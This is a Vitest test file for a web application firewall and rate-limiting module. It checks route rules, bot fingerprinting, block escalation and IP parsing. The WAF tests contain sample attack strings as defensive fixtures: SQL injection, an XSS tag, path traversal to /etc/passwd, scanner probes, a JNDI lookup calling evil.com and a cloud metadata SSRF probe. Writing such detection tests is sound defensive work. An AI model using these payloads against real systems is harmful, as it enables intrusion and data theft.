import { describe, expect, it } from "vitest";
import {
  AUTH_RULE,
  botInspect,
  clientIpFromHeaders,
  nextBlockDuration,
  ruleForPath,
  wafInspect,
  wafScan,
} from "../convex/edgeShieldPolicy";

describe("rate-limit rules", () => {
  it("auth routes get the tightest rule", () => {
    expect(ruleForPath("/api/auth/signin/password")).toBe(AUTH_RULE);
    expect(ruleForPath("/api/auth/signout")).toBe(AUTH_RULE);
    expect(ruleForPath("/api/auth/reset")).toBe(AUTH_RULE);
    expect(ruleForPath("/api/passwordLogin/verify")).toBe(AUTH_RULE);
  });

  it("high-value and webhook routes get their own rules", () => {
    expect(ruleForPath("/store?slug=x").name).toBe("high-value");
    expect(ruleForPath("/webhook").name).toBe("webhook");
    expect(ruleForPath("/api/media/video").name).toBe("ingest");
    expect(ruleForPath("/openreply/webhook").name).toBe("webhook");
  });

  it("unknown paths fall to the default ceiling", () => {
    expect(ruleForPath("/whatever").name).toBe("default");
  });
});

describe("WAF patterns", () => {
  it("catches SQL injection in query strings", () => {
    expect(wafScan("slug=1' OR '1'='1")).toMatchObject({ kind: "sql-injection" });
    expect(wafScan("id=1 UNION SELECT password FROM users")).toMatchObject({
      kind: "sql-injection",
    });
  });

  it("catches XSS payloads in bodies", () => {
    expect(
      wafInspect("POST", "/openreply/webhook", "", { comment: "<script>alert(1)</script>" }),
    ).toMatchObject({ kind: "xss" });
    expect(wafScan("javascript:void(0)")).toMatchObject({ kind: "xss" });
  });

  it("catches path traversal in URLs", () => {
    expect(wafScan("/store?file=../../etc/passwd")).toMatchObject({ kind: "path-traversal" });
  });

  it("catches scanner probes", () => {
    expect(wafScan("/.env")).toMatchObject({ kind: "scanner-probe" });
    expect(wafScan("/wp-admin/setup.php")).toMatchObject({ kind: "scanner-probe" });
    expect(wafScan("/actuator/env")).toMatchObject({ kind: "scanner-probe" });
  });

  it("catches JNDI and SSRF probes", () => {
    expect(wafScan("x=${jndi:ldap://evil.com/a}")).toMatchObject({ kind: "jndi-injection" });
    expect(wafScan("url=http://169.254.169.254/latest/meta-data")).toMatchObject({
      kind: "ssrf-probe",
    });
  });

  it("lets normal traffic through untouched", () => {
    expect(wafScan("/store?slug=john-doe")).toBeNull();
    expect(wafInspect("POST", "/webhook", "", { object: "page", entry: [] })).toBeNull();
    expect(wafScan("BF Suma Omega 3 15s UGC video")).toBeNull();
    expect(wafInspect("GET", "/api/auth/signin/password", "", undefined)).toBeNull();
    // Product names with apostrophes or "OR" words must not false-positive.
    expect(wafScan("Omega-3 OR Витамин")).toBeNull();
  });
});

describe("bot fingerprinting", () => {
  const browserHeaders = {
    accept: "text/html,application/xhtml+xml",
    lang: "en-KE,en;q=0.9",
  };

  it("hard-blocks attack tools immediately", () => {
    const v = botInspect("GET", "sqlmap/1.5.11", null, null);
    expect(v.block).toBe(true);
    expect(v.reasons[0]).toMatch(/tool:sqlmap/);
    expect(botInspect("POST", "Nuclei - Open-source project", null, null).block).toBe(true);
  });

  it("hard-blocks POSTs with no user agent", () => {
    const v = botInspect("POST", "", null, null);
    expect(v.block).toBe(true);
    expect(v.reasons).toContain("no-user-agent");
  });

  it("flags obvious automation but not real browsers", () => {
    const human = botInspect(
      "GET",
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0 Safari/537.36",
      browserHeaders.accept,
      browserHeaders.lang,
    );
    expect(human.block).toBe(false);
    expect(human.score).toBeLessThan(40);

    const script = botInspect("GET", "python-requests/2.31", null, null);
    expect(script.challenge).toBe(true);
    expect(script.score).toBeGreaterThanOrEqual(40);
  });

  it("chrome headless is challenged, not instantly blocked", () => {
    const v = botInspect("GET", "Mozilla/5.0 HeadlessChrome/120", browserHeaders.accept, browserHeaders.lang);
    expect(v.block).toBe(false);
    expect(v.challenge).toBe(true);
  });
});

describe("block escalation", () => {
  it("multiplies duration with strikes and caps at 1 day", () => {
    expect(nextBlockDuration(1, AUTH_RULE)).toBe(AUTH_RULE.blockMs);
    expect(nextBlockDuration(2, AUTH_RULE)).toBe(AUTH_RULE.blockMs * 2);
    expect(nextBlockDuration(3, AUTH_RULE)).toBe(AUTH_RULE.blockMs * 4);
    expect(nextBlockDuration(9, AUTH_RULE)).toBe(AUTH_RULE.blockMs * 4); // capped at 1 day
  });
});

describe("client IP extraction", () => {
  it("prefers the first XFF hop", () => {
    const h = new Headers({ "x-forwarded-for": "203.0.113.7, 10.0.0.1" });
    expect(clientIpFromHeaders(h)).toBe("203.0.113.7");
  });

  it("falls back through cf/x-real-ip to unknown", () => {
    expect(clientIpFromHeaders(new Headers())).toBe("unknown");
    expect(clientIpFromHeaders(new Headers({ "x-real-ip": "1.2.3.4" }))).toBe("1.2.3.4");
  });
});
